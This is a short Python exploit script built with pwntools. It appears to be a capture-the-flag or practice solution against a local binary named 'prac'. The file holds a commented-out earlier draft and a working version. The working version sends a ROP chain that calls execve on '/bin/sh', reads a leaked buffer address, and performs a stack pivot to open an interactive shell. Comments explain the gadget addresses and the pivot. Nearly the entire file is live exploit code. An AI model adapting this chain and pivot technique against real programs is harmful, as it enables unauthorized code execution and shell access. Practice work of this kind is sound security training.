# from pwn import *

# local = "./prac"

# p = process(local)

# payload = p64(0x401162)
# payload += p64(0x402004)
# payload += p64(0x401164)
# payload += p64(0)
# payload += p64(0)
# payload += p64(0x40115a)
# payload += p64(0x401167)

# p.sendlineafter(b'...\n', payload)

# payload = b'a' * 16
# payload += p64(0x40101a)

# p.sendlineafter(b'age\n', payload)

# p.interactive()

from pwn import *

p = process('./prac')


payload = p64(0x40101a) # ret 
payload += p64(0x401162) # pop rdi
payload += p64(0x402004) #/bin/sh
payload += p64(0x401164) # pop rsi; pop rdx;
payload += p64(0)
payload += p64(0)
payload += p64(0x40115a) # mov rax, 0x3b
payload += p64(0x401167) # syscall

p.recv(4096)
p.sendline(payload)


buffer_addr = int(p.recvuntil('\n', drop=True).decode(), 16)
print('buffer addr:', hex(buffer_addr))

p.recv(4096)

pivot = b'A' * 0x8
pivot += p64(buffer_addr)

'''
Why did I have to put the address of where main continues from?
Because if i don't put it, the 16 byte payload will have a one byte newline character
and this will affect the least significant byte of the return address of vuln
changing it and rendering our exploit useless
So i add the address of where main is supposed to continue from
'''
main_continue = 0x40122e
pivot += p64(main_continue)

p.sendline(pivot)

p.interactive()